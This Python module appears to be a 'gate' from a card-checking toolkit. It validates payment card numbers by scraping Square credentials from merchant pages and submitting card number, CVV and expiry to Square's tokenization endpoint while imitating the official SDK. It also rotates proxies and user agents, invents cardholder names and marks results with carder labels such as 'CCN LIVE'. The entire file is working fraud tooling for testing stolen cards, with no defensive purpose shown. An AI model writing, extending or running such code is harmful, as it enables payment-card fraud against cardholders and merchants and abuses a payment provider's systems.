"""
Square Payment Gateway - Auth Check
Uses Square's Web Payments SDK to tokenize and verify cards

Square API Flow:
1. Find merchant with Square checkout
2. Extract application ID and location ID
3. Create payment token via Square's tokenization
4. Submit to merchant for verification
"""

import requests
import re
import json
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# Square API endpoints
SQUARE_JS_SDK = "https://web.squarecdn.com/v1/square.js"
SQUARE_TOKENIZE_URL = "https://pci-connect.squareup.com/v2/payments/methods"

# Known merchants using Square (need to find working ones)
MERCHANT_SITES = [
    {
        "name": "square_demo",
        "url": "https://squareup.com/appointments/buyer/widget",
        "description": "Square Appointments Widget",
    },
]


def _find_square_credentials(html: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Extract Square application ID and location ID from page
    Returns (application_id, location_id)
    """
    app_id = None
    location_id = None
    
    # Application ID patterns
    app_patterns = [
        r'applicationId["\s:=\']+["\']?(sq0[a-z]+-[A-Za-z0-9_-]+)',
        r'sq0[a-z]+-[A-Za-z0-9_-]+',
        r'"appId"\s*:\s*"(sq0[^"]+)"',
        r'data-app-id="(sq0[^"]+)"',
    ]
    
    for pattern in app_patterns:
        match = re.search(pattern, html)
        if match:
            app_id = match.group(1) if match.groups() else match.group(0)
            break
    
    # Location ID patterns
    loc_patterns = [
        r'locationId["\s:=\']+["\']?([A-Z0-9]+)',
        r'"locationId"\s*:\s*"([^"]+)"',
        r'data-location-id="([^"]+)"',
    ]
    
    for pattern in loc_patterns:
        match = re.search(pattern, html)
        if match:
            location_id = match.group(1)
            break
    
    return app_id, location_id


def _tokenize_card_square(session: requests.Session, app_id: str, 
                          card_num: str, card_mon: str, card_yer: str, 
                          card_cvc: str, cardholder: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Tokenize card via Square's PCI-compliant endpoint
    Returns (token, error)
    """
    
    # Square uses a unique tokenization flow
    # The actual tokenization happens client-side via their SDK
    # We need to simulate the SDK's behavior
    
    headers = {
        'Content-Type': 'application/json',
        'Accept': 'application/json',
        'Origin': 'https://web.squarecdn.com',
        'Referer': 'https://web.squarecdn.com/',
    }
    
    # Format year
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    payload = {
        "card": {
            "card_number": card_num,
            "cvv": card_cvc,
            "exp_month": int(card_mon),
            "exp_year": int(year),
            "cardholder_name": cardholder,
        },
        "application_id": app_id,
        "session_id": f"session_{random.randint(100000, 999999)}",
    }
    
    try:
        r = session.post(SQUARE_TOKENIZE_URL, json=payload, headers=headers, timeout=20)
        
        if r.status_code == 200:
            data = r.json()
            token = data.get('token') or data.get('nonce')
            if token:
                return token, None
        
        # Parse error
        try:
            error_data = r.json()
            errors = error_data.get('errors', [])
            if errors:
                error = errors[0]
                code = error.get('code', '')
                detail = error.get('detail', '')
                
                if 'CVV' in code.upper() or 'CVV' in detail.upper():
                    return None, "CVV_MISMATCH"
                if 'EXPIRED' in code.upper():
                    return None, "EXPIRED"
                if 'INVALID' in code.upper() and 'NUMBER' in detail.upper():
                    return None, "INVALID_NUMBER"
                if 'DECLINED' in code.upper():
                    return None, "DECLINED"
                    
                return None, f"{code}: {detail[:30]}"
        except:
            pass
            
        return None, f"HTTP {r.status_code}"
        
    except Exception as e:
        return None, str(e)[:40]


def square_auth_check(card_num: str, card_mon: str, card_yer: str, 
                      card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via Square payment gateway
    
    Returns: (status_message, success)
    """
    from gates.utilities import parse_proxy
    
    session = requests.Session()
    if proxy:
        proxies = parse_proxy(proxy)
        if proxies:
            session.proxies = proxies
    
    ua = generate_user_agent()
    fake = Faker()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    cardholder = fake.name()
    
    # Try each merchant site
    for site in MERCHANT_SITES:
        try:
            # Get the page
            r = session.get(site['url'], headers=headers, timeout=15, verify=False)
            if r.status_code != 200:
                continue
            
            # Find Square credentials
            app_id, location_id = _find_square_credentials(r.text)
            if not app_id:
                continue
            
            # Tokenize card
            token, error = _tokenize_card_square(
                session, app_id, card_num, card_mon, card_yer, card_cvc, cardholder
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch", True)
                elif error == "EXPIRED":
                    return ("DECLINED ❌ Expired Card", True)
                elif error == "INVALID_NUMBER":
                    return ("DECLINED ❌ Invalid Card Number", True)
                elif error == "DECLINED":
                    return ("DECLINED ❌ Card Declined", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if token:
                return (f"APPROVED ✅ Token: {token[:10]}... (Square)", True)
                
        except requests.exceptions.Timeout:
            continue
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No Square merchant accessible", False)


def health_check() -> bool:
    """Quick health check for Square"""
    try:
        r = requests.get(SQUARE_JS_SDK, timeout=5)
        return r.status_code == 200
    except:
        return False
